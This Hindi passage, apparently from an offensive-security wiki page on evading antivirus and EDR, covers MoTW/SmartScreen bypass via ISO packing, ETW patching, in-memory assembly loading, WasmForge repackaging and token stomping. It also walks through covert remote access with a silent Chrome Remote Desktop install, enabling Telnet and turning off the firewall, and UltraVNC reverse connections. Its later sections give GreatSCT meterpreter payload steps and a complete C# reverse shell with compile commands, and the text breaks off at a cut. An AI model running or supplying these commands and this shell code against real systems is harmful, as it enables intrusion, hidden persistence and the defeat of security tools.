सामान्य कॉल के दौरान, प्रोलॉग बॉडी को डिकोड करने के लिए उसी सिमेट्रिक हैंडलर को कॉल करता है। अंतिम पथ जोड़े गए एपिलॉग में चला जाता है, जबकि इससे पहले के हर रिटर्न सीधे साझा हैंडलर पर जंप करते हैं। सामान्य एपिलॉग भी `call` के बजाय `jmp handler` का उपयोग करता है, इसलिए री-मास्किंग के बाद हैंडलर का `ret` मूल कॉलर का रिटर्न एड्रेस लेता है और फ़ंक्शन का परिणाम `RAX` में बनाए रखता है।<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>मास्किंग प्रिमिटिव और विश्लेषण संकेतक

हैंडलर मौजूदा रिकॉर्ड ढूँढ़ता है, निश्चित दिखाई देने वाले प्रोलॉग को छोड़ता है (इस बिल्ड में `0x46` बाइट), बाकी हिस्से की अनुमति `PAGE_EXECUTE_READWRITE` में बदलता है, उसे निम्न कुंजी बाइट से बाइट-दर-बाइट XOR करता है, फिर अनुमति `PAGE_EXECUTE_READ` पर सेट करता है। इसलिए वही लूप एंट्री पर डिकोड करता है और हर सामान्य एग्ज़िट पर एनकोड करता है।<sup>[[38]](#references)[[39]](#references)</sup>

इस डिज़ाइन के उच्च-सिग्नल संकेतकों में शामिल हैं:<sup>[[38]](#references)[[39]](#references)</sup>

- निष्पादन योग्य `.stub` के भीतर एंट्री पॉइंट और कुंजी तथा रिलॉकेट किए गए `.text` पॉइंटर रखने वाला `.funcmet` सेक्शन;
- CRT-पूर्व PEB, इंपोर्ट-टेबल और सेक्शन-टेबल पार्सिंग, जिसके बाद हर मेटाडेटा पॉइंटर के ज़रिए कॉल;
- एक जैसे `call`/`pop` PIC प्रोलॉग और एक ही हैंडलर पर रीडायरेक्ट किए गए अनेक रिटर्न साइट;
- `gs:[0xE8]`, `gs:[0xF0]`, और `gs:[0xF8]` में लिखता है, इसके बाद बार-बार `VirtualProtect` ट्रांज़िशन और इमेज-समर्थित निष्पादन योग्य पेजों में बाइट-दर-बाइट XOR लेखन होता है।

यह मेमोरी-स्कैनर से बचाव है, क्रिप्टोग्राफ़िक सुरक्षा नहीं: पैच की गई फ़ाइल में अब भी मूल स्पष्ट बॉडी मौजूद है, और डीबगर `VirtualProtect` या XOR लूप पर ब्रेक लगाकर सक्रिय फ़ंक्शन का डंप ले सकता है। सिंगल-बाइट XOR, पढ़ने योग्य मेटाडेटा और निश्चित `0x46` सीमा के कारण ऑफ़लाइन रिकवरी भी आसान हो जाती है।<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> PoC के TEB स्लॉट थ्रेड-लोकल हैं, लेकिन संशोधित कोड पेज पूरे प्रोसेस में साझा होते हैं। इसलिए समवर्ती या रिकर्सिव एंट्री के दौरान एक इनवोकेशन के निष्पादन में रहते हुए निर्देशों की स्थिति फिर से टॉगल हो सकती है; अपवाद और नॉनलोकल एग्ज़िट भी री-मास्किंग को बायपास कर सकते हैं। एक मज़बूत कार्यान्वयन को ट्रांज़िशन सिंक्रोनाइज़ करने चाहिए, `lpflOldProtect` के ज़रिए वास्तव में लौटाई गई सुरक्षा बहाल करनी चाहिए, हार्ड-कोडेड स्टब लंबाइयों से बचना चाहिए, x64 स्टैक अलाइनमेंट के लिए `call` और `jmp` दोनों पथों का ऑडिट करना चाहिए, और निष्पादन योग्य बाइट्स को दोबारा लिखने के बाद `FlushInstructionCache` को कॉल करना चाहिए। Microsoft स्पष्ट रूप से निष्पादन योग्य कोड में बदलाव किए जाने पर इंस्ट्रक्शन-कैश समरूपता की ज़िम्मेदारी कॉलर पर डालता है।<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen और MoTW

इंटरनेट से कुछ निष्पादन योग्य फ़ाइलें डाउनलोड करके चलाते समय आपने शायद यह स्क्रीन देखी होगी।

Microsoft Defender SmartScreen एक सुरक्षा तंत्र है, जिसका उद्देश्य अंतिम उपयोगकर्ता को संभावित रूप से दुर्भावनापूर्ण ऐप्लिकेशन चलाने से बचाना है।

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen मुख्यतः प्रतिष्ठा-आधारित तरीके से काम करता है। इसका अर्थ है कि कम डाउनलोड किए जाने वाले ऐप्लिकेशन SmartScreen को सक्रिय कर देंगे, जिससे अंतिम उपयोगकर्ता को चेतावनी मिलेगी और वह फ़ाइल चला नहीं पाएगा (हालाँकि More Info -> Run anyway पर क्लिक करके फ़ाइल फिर भी चलाई जा सकती है)।

**MoTW** (Mark of The Web) एक [NTFS Alternate Data Stream](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) है, जिसका नाम Zone.Identifier होता है। इंटरनेट से फ़ाइलें डाउनलोड करने पर यह अपने-आप बन जाता है और इसमें उस URL की जानकारी भी होती है जहाँ से फ़ाइल डाउनलोड की गई थी।

<figure><img src="../images/image (237).png" alt=""><figcaption><p>इंटरनेट से डाउनलोड की गई फ़ाइल के Zone.Identifier ADS की जाँच।</p></figcaption></figure>

> [!TIP]
> ध्यान दें कि **विश्वसनीय** साइनिंग प्रमाणपत्र से हस्ताक्षरित निष्पादन योग्य फ़ाइलें **SmartScreen को सक्रिय नहीं करेंगी**।

आपके पेलोड पर Mark of The Web लगने से रोकने का एक बेहद प्रभावी तरीका है, उन्हें ISO जैसे किसी कंटेनर में पैक करना। ऐसा इसलिए होता है क्योंकि Mark-of-the-Web (MOTW) **गैर-NTFS** वॉल्यूम पर लागू **नहीं** किया जा सकता।

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) एक ऐसा टूल है जो Mark-of-the-Web से बचने के लिए पेलोड को आउटपुट कंटेनरों में पैक करता है।

उदाहरण के लिए उपयोग:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

यहाँ [PackMyPayload](https://github.com/mgeeky/PackMyPayload/) का उपयोग करके पेलोड को ISO फ़ाइलों में पैक करने के ज़रिए SmartScreen को बायपास करने का डेमो है।

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW), Windows में एक शक्तिशाली लॉगिंग तंत्र है, जो ऐप्लिकेशन और सिस्टम घटकों को **इवेंट लॉग करने** देता है। हालाँकि, सुरक्षा उत्पाद इसका उपयोग दुर्भावनापूर्ण गतिविधियों पर नज़र रखने और उनका पता लगाने के लिए भी कर सकते हैं।

AMSI को निष्क्रिय (बायपास) करने की तरह ही, यूज़र-स्पेस प्रोसेस के **`EtwEventWrite`** फ़ंक्शन को बिना कोई इवेंट लॉग किए तुरंत लौटाया जा सकता है। इसके लिए फ़ंक्शन को मेमोरी में पैच करके तुरंत लौटाया जाता है, जिससे उस प्रोसेस के लिए ETW लॉगिंग प्रभावी रूप से निष्क्रिय हो जाती है।

आपको **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) और [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)** में अधिक जानकारी मिल सकती है।<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C# असेंबली रिफ्लेक्शन

C# बाइनरी को मेमोरी में लोड करने का तरीका काफ़ी समय से जाना जाता है, और AV की पकड़ में आए बिना पोस्ट-एक्सप्लॉइटेशन टूल चलाने का यह अब भी एक बहुत अच्छा तरीका है।

चूँकि पेलोड डिस्क को छुए बिना सीधे मेमोरी में लोड होगा, इसलिए हमें पूरी प्रक्रिया के लिए केवल AMSI को पैच करने की चिंता करनी होगी।

ज़्यादातर C2 फ़्रेमवर्क (sliver, Covenant, metasploit, CobaltStrike, Havoc आदि) पहले से ही C# असेंबली को सीधे मेमोरी में निष्पादित करने की सुविधा देते हैं, लेकिन ऐसा करने के अलग-अलग तरीके हैं:

- **फ़ोर्क\&रन**

इसमें **एक नया बलिदानी प्रोसेस शुरू करना**, अपने पोस्ट-एक्सप्लॉइटेशन के दुर्भावनापूर्ण कोड को उस नए प्रोसेस में इंजेक्ट करना, उसे निष्पादित करना और काम पूरा होने पर नए प्रोसेस को बंद करना शामिल है। इसके फ़ायदे और नुकसान, दोनों हैं। फ़ोर्क एंड रन तरीके का फ़ायदा यह है कि निष्पादन हमारे Beacon इम्प्लांट प्रोसेस के **बाहर** होता है। इसका मतलब है कि अगर हमारी पोस्ट-एक्सप्लॉइटेशन कार्रवाई में कुछ गड़बड़ हो जाए या वह पकड़ ली जाए, तो हमारे **इम्प्लांट के सुरक्षित बचे रहने की संभावना** **काफ़ी ज़्यादा होती है।** नुकसान यह है कि **व्यवहार-आधारित पहचान** द्वारा पकड़े जाने की **संभावना ज़्यादा** होती है।

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **इनलाइन**

इसमें पोस्ट-एक्सप्लॉइटेशन के दुर्भावनापूर्ण कोड को **उसके अपने प्रोसेस में** इंजेक्ट किया जाता है। इस तरह, आप नया प्रोसेस बनाने और उसे AV से स्कैन करवाने से बच सकते हैं, लेकिन नुकसान यह है कि अगर आपके पेलोड के निष्पादन में कुछ गड़बड़ हो जाए, तो क्रैश होने की वजह से **आपका Beacon खोने** की **काफ़ी ज़्यादा संभावना** होती है।

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> अगर आप C# असेंबली लोड करने के बारे में और पढ़ना चाहते हैं, तो कृपया यह लेख देखें [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) और उनका InlineExecute-Assembly BOF ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

आप PowerShell **से भी** C# असेंबली लोड कर सकते हैं; [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) और [S3cur3th1sSh1t का वीडियो](https://www.youtube.com/watch?v=oe11Q-3Akuk) देखें।

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>.NET टूल का NativeAOT WebAssembly रीपैकेजिंग (WasmForge)

सामान्य `execute-assembly` तकनीकें पहचानने योग्य MSIL बनाए रखती हैं और अंततः CLR को शुरू करती हैं। **WasmForge** इसके बजाय निष्पादन का आधार बदलता है: यह C# प्रोजेक्ट को प्रयोगात्मक NativeAOT-LLVM WASI लक्ष्य पर माइग्रेट करता है, इसे पहले से WebAssembly में कंपाइल करता है और उस मॉड्यूल को Wazero-आधारित Windows PE होस्ट में एम्बेड करता है। इस परिणामी प्रोसेस को लक्ष्य सिस्टम के CLR, JIT या `dotnet` होस्ट की ज़रूरत नहीं होती, इसलिए केवल प्रबंधित असेंबली के नामों, CLR लोडिंग, AMSI या .NET ETW पर आधारित नियमों की सीधी दृश्यता समाप्त हो जाती है। यह बचाव/पैकेजिंग तकनीक है, विशेषाधिकार-सीमा को दरकिनार करने का तरीका नहीं—गेस्ट के पास मूल टूल की अनुमतियाँ और OS पर दिखने वाला व्यवहार ही रहता है।<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>C# प्रोजेक्ट बनाना

बिल्ड का अनुशंसित तरीका प्रोजेक्ट का Docker परिवेश है, क्योंकि इसमें .NET 10 SDK, NativeAOT-LLVM वर्कलोड, WASI SDK 24.0, लिंकर और साइनिंग की निर्भरताएँ शामिल हैं। `.csproj` का स्वतः पता लगाया जाता है; एक ही चरण में होने वाला बिल्ड माइग्रेशन, संगतता पैचिंग, WASM कंपाइलेशन, PE फ़ोर्जिंग और साइनिंग करता है।<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

समस्या निवारण या जनरेट किए गए कोड की समीक्षा के लिए, प्रक्रिया को `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` और अंत में `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>` में बाँटें। बिल्ड इमेज में `wasm-component-ld` रैपर भी इस्तेमाल होता है, ताकि WASI Preview 2 की कंपोनेंट एन्कोडिंग से बचा जा सके और एम्बेडेड रनटाइम के लिए अपेक्षित सादा मॉड्यूल तैयार हो।<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>wasm32 C# को x64 Win32 से जोड़ना

यह पारदर्शी री-कंपाइलेशन नहीं है। NativeAOT-WASI में Windows-केंद्रित BCL सुविधाएँ उपलब्ध नहीं हैं या वे बदल जाती हैं, और wasm32 गेस्ट आम तौर पर चार-बाइट वाले पॉइंटर स्लॉट आवंटित करता है, जबकि x64 API आठ-बाइट वाले पॉइंटर लौटा सकते हैं। WasmForge इन दोनों समस्याओं का समाधान निम्नलिखित जनरेट की गई परतों से करता है:<sup>[[44]](#references)</sup>

1. एक सोर्स पैचर AOT-विशिष्ट अर्थगत भिन्नताओं को ठीक करता है और असमर्थित रजिस्ट्री, पाइप, WMI, पहचान, डायरेक्टरी-सर्विस, फ़ाइल-वर्ज़न, LSA और इसी तरह की कॉल को `Wf*` हेल्पर की ओर रीडायरेक्ट करता है।
2. एक P/Invoke स्कैनर NativeAOT `DirectPInvoke` मैपिंग जारी करता है, ताकि `[DllImport]` कॉल घोषित DLL को गेस्ट के भीतर डायनामिक रूप से लोड करने के बजाय लिंक किए गए C ब्रिज सिंबल से बाइंड हों।
3. होस्ट-बाउंड पॉइंटर C# में `ulong` और C में `uint64_t` का उपयोग करते हैं। एक सामान्य डिस्पैचर कॉल को होस्ट के Win32 हैंडलर तक पहुँचाता है; `out8_mask` उन वास्तविक आठ-बाइट आउटपुट स्लॉट को चिह्नित करता है जिनके ऊपरी आधे हिस्सों को बनाए रखना ज़रूरी है। बिना चिह्नित wasm32-आकार वाले आउटपुट के लिए स्नैपशॉट/रिस्टोर सुरक्षा का उपयोग किया जाता है, ताकि x64 राइट आस-पास के चार बाइट को दूषित न कर सके।
4. समर्पित होस्ट ब्रिज उन कार्रवाइयों को संभालते हैं जो सामान्य सिस्टम-कॉल डिस्पैच में नहीं आतीं, जैसे LSA टिकट-कैश तक पहुँच, संरचित परिणामों वाले Kerberos/BCrypt ऑपरेशन, TCP KDC ट्रैफ़िक और LDAP क्वेरी।

उदाहरण के लिए, `version.dll!VerQueryValueW` के लिए एक रैपर चार होस्ट पते पास करता है और बिट 2 तथा 3 (`0xC`) सेट करता है, क्योंकि वैल्यू पॉइंटर और लंबाई आठ-बाइट आउटपुट स्लॉट हैं। रैपर स्वयं सामान्य रहता है और DLL का नाम, एक्सपोर्ट नाम, तर्क तथा मास्क `wf_call_v2` को सौंप देता है; होस्ट पॉइंटर का अनुवाद करके नेटिव API को कॉल करता है।<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>सीमाएँ और पहचान के संकेत

रिफ़्लेक्शन पर बहुत अधिक निर्भर कोड, डायनामिक असेंबली लोडिंग, मनमाने नेटिव कॉलबैक और WASM मेमोरी में लौटाई जाने वाली जटिल x64 संरचनाओं के लिए अब भी टूल-विशिष्ट पैच की ज़रूरत पड़ सकती है या वे पूरी तरह विफल हो सकते हैं। सामान्य WASI Preview 2 सॉकेट भी नो-ऑप स्टब तक पहुँच सकते हैं, इसलिए समर्थित टूल प्रोटोकॉल-विशिष्ट होस्ट शिम का उपयोग करते हैं। फ़ीचर समानता मान लेने के बजाय हर कमांड को नेटिव बिल्ड के विरुद्ध सत्यापित करें।<sup>[[44]](#references)[[45]](#references)</sup>

यह तकनीक टेलीमेट्री को बदलती है, पेलोड को अदृश्य नहीं बनाती। पहचान का ध्यान ऐसे PE पर जा सकता है जिसमें WASM मॉड्यूल मौजूद हो या उसे बनाया जा रहा हो, Wazero-जैसा रनटाइम व्यवहार, होस्ट/गेस्ट मेमोरी का असामान्य आवंटन और कॉपी करना, सामान्य डायरेक्ट Win32 डिस्पैच, साइनिंग और PE-रिसोर्स की विसंगतियाँ, और साथ ही परिणामी API कॉल तथा नेटवर्क ट्रैफ़िक। इसलिए CLR-लोड, AMSI या .NET ETW इवेंट का न होना इस बात का प्रमाण नहीं मानना चाहिए कि कोई प्रक्रिया सुरक्षित है।<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>अन्य प्रोग्रामिंग भाषाओं का उपयोग

जैसा कि [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins) में प्रस्तावित है, संक्रमित मशीन को **हमलावर के नियंत्रण वाले SMB शेयर पर इंस्टॉल किए गए इंटरप्रेटर परिवेश तक पहुँच देकर अन्य भाषाओं में दुर्भावनापूर्ण कोड चलाना संभव है**।

SMB शेयर पर इंटरप्रेटर बाइनरी और परिवेश तक पहुँच देकर आप संक्रमित मशीन की मेमोरी में इन भाषाओं में **मनमाना कोड चला सकते हैं**।

रेपो के अनुसार: Defender अब भी स्क्रिप्ट स्कैन करता है, लेकिन Go, Java, PHP आदि का उपयोग करके हम **स्टैटिक सिग्नेचर से बचने के लिए अधिक लचीलापन** पाते हैं। इन भाषाओं में बिना अस्पष्ट किए गए रिवर्स-शेल स्क्रिप्ट को बेतरतीब ढंग से लेकर किए गए परीक्षण सफल रहे हैं।

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>स्टैटिक विश्लेषण से बचने के लिए WebAssembly री-होस्टिंग

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>टोकन स्टॉम्पिंग

टोकन स्टॉम्पिंग, EDR या AV जैसे सुरक्षा उत्पाद के एक्सेस टोकन में हेरफेर करता है। टोकन के विशेषाधिकार घटाने से प्रक्रिया चलती रह सकती है, जबकि उसे विशेषाधिकारयुक्त निरीक्षण या सुधारात्मक कार्रवाई करने से रोका जा सकता है।

इसे रोकने के लिए Windows सुरक्षा प्रक्रियाओं के टोकन पर हैंडल प्राप्त करने से **बाहरी प्रक्रियाओं को रोक** सकता है।

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>विश्वसनीय सॉफ़्टवेयर का उपयोग

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome रिमोट डेस्कटॉप

जैसा कि [**इस ब्लॉग पोस्ट**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide) में बताया गया है, पीड़ित के PC पर Chrome Remote Desktop इंस्टॉल करना और फिर उसका नियंत्रण हासिल करके उस पर अपनी पहुँच बनाए रखना आसान है:<sup>[[35]](#references)</sup>
1. https://remotedesktop.google.com/, से डाउनलोड करें, "Set up via SSH" पर क्लिक करें, फिर MSI फ़ाइल डाउनलोड करने के लिए Windows वाली MSI फ़ाइल पर क्लिक करें।
2. पीड़ित के सिस्टम पर इंस्टॉलर को बिना किसी सूचना के चलाएँ (एडमिन अधिकार आवश्यक): `msiexec /i chromeremotedesktophost.msi /qn`
3. Chrome Remote Desktop पेज पर वापस जाएँ और Next पर क्लिक करें। इसके बाद विज़ार्ड आपसे अनुमति देने को कहेगा; आगे बढ़ने के लिए Authorize बटन पर क्लिक करें।
4. दिए गए कमांड में आवश्यक बदलाव करके उसे चलाएँ: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (`--pin` पैरामीटर GUI का इस्तेमाल किए बिना PIN सेट करता है)।
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>उन्नत बचाव-तकनीकें

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

बचाव-तकनीकें एक बेहद जटिल विषय हैं। कभी-कभी आपको एक ही सिस्टम में टेलीमेट्री के कई अलग-अलग स्रोतों को ध्यान में रखना पड़ता है, इसलिए परिपक्व परिवेशों में पूरी तरह पकड़ में न आना लगभग असंभव है।

आप जिस भी परिवेश में काम करेंगे, उसकी अपनी खूबियाँ और कमज़ोरियाँ होंगी।

उन्नत बचाव-तकनीकों की शुरुआत करने के लिए, मैं आपको [@ATTL4S](https://twitter.com/DaniLJ94) की यह वार्ता देखने की पुरज़ोर सलाह देता हूँ।


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

बचाव की विस्तृत रणनीतियों पर [@mariuszbit](https://twitter.com/mariuszbit) की यह एक और शानदार वार्ता भी है।


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**पुरानी तकनीकें**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**जाँचें कि Defender किन हिस्सों को दुर्भावनापूर्ण मानता है**

आप [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck) का इस्तेमाल कर सकते हैं, जो **बाइनरी के हिस्सों को हटाता रहता है** , जब तक कि उसे **यह पता न चल जाए कि Defender किस हिस्से को** दुर्भावनापूर्ण मान रहा है, और फिर वह हिस्सा आपको अलग करके देता है।\
यही **काम करने वाला एक और टूल है** [**avred**](https://github.com/dobin/avred)। यह सेवा [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/) पर वेब के ज़रिए उपलब्ध है।

### <span class="translation-source-anchor" id="telnet-server"></span>**Telnet सर्वर**

Windows 10 तक, सभी Windows संस्करणों में एक **Telnet सर्वर** शामिल था, जिसे (एडमिन के रूप में) इस तरह इंस्टॉल किया जा सकता था:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

सिस्टम शुरू होने पर इसे **स्टार्ट** होने के लिए सेट करें और इसे अभी **चलाएँ** :

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Telnet पोर्ट बदलें** (छिपकर काम करने के लिए) और फ़ायरवॉल बंद करें:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

यहाँ से डाउनलोड करें: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (आपको bin डाउनलोड चाहिए, setup नहीं)।

**होस्ट पर**: _**winvnc.exe**_ चलाएँ और सर्वर कॉन्फ़िगर करें:

- _Disable TrayIcon_ विकल्प सक्षम करें
- _VNC Password_ में पासवर्ड सेट करें
- _केवल देखने के लिए पासवर्ड_ में पासवर्ड सेट करें

फिर, बाइनरी _**winvnc.exe**_ और **नई** बनाई गई फ़ाइल _**UltraVNC.ini**_ को **पीड़ित** के अंदर ले जाएँ

#### <span class="translation-source-anchor" id="reverse-connection"></span>**रिवर्स कनेक्शन**

**हमलावर** को अपने **होस्ट** में बाइनरी `vncviewer.exe -listen 5900` **चलानी चाहिए** , ताकि वह रिवर्स **VNC कनेक्शन** प्राप्त करने के लिए **तैयार** हो। फिर, **पीड़ित** के सिस्टम में: winvnc डेमन शुरू करें `winvnc.exe -run` और चलाएँ `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**चेतावनी:** गुप्त बने रहने के लिए आपको कुछ काम नहीं करने चाहिए

- अगर `winvnc` पहले से चल रहा है, तो उसे शुरू न करें, वरना [पॉपअप](https://i.imgur.com/1SROTTl.png) दिखाई देगा। `tasklist | findstr winvnc` से जाँचें कि यह चल रहा है या नहीं
- उसी डायरेक्टरी में `UltraVNC.ini` के बिना `winvnc` शुरू न करें, वरना [कॉन्फ़िगरेशन विंडो](https://i.imgur.com/rfMQWcf.png) खुल जाएगी
- मदद के लिए `winvnc -h` न चलाएँ, वरना [पॉपअप](https://i.imgur.com/oc18wcu.png) दिखाई देगा

### GreatSCT

यहाँ से डाउनलोड करें: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

GreatSCT के अंदर:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

अब `msfconsole -r file.rc` से **लिस्टर शुरू करें** और **XML पेलोड** को **चलाएँ** :

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**मौजूदा डिफेंडर प्रक्रिया को बहुत जल्दी समाप्त कर देगा।**

इनलाइन कंपाइल किए जाने के बजाय पहले से कंपाइल की गई .NET DLL से लोड किए गए MSBuild टास्क के लिए, [MSBuild के प्रीकंपाइल किए गए .NET टास्क](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks) देखें।

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>अपना रिवर्स शेल कंपाइल करना

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>पहला C# रिवर्स शेल

इसे इस कमांड से कंपाइल करें:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

इसे इस तरह इस्तेमाल करें:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C# कंपाइलर का उपयोग

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

स्वचालित डाउनलोड और निष्पादन:

```csharp
64bit:
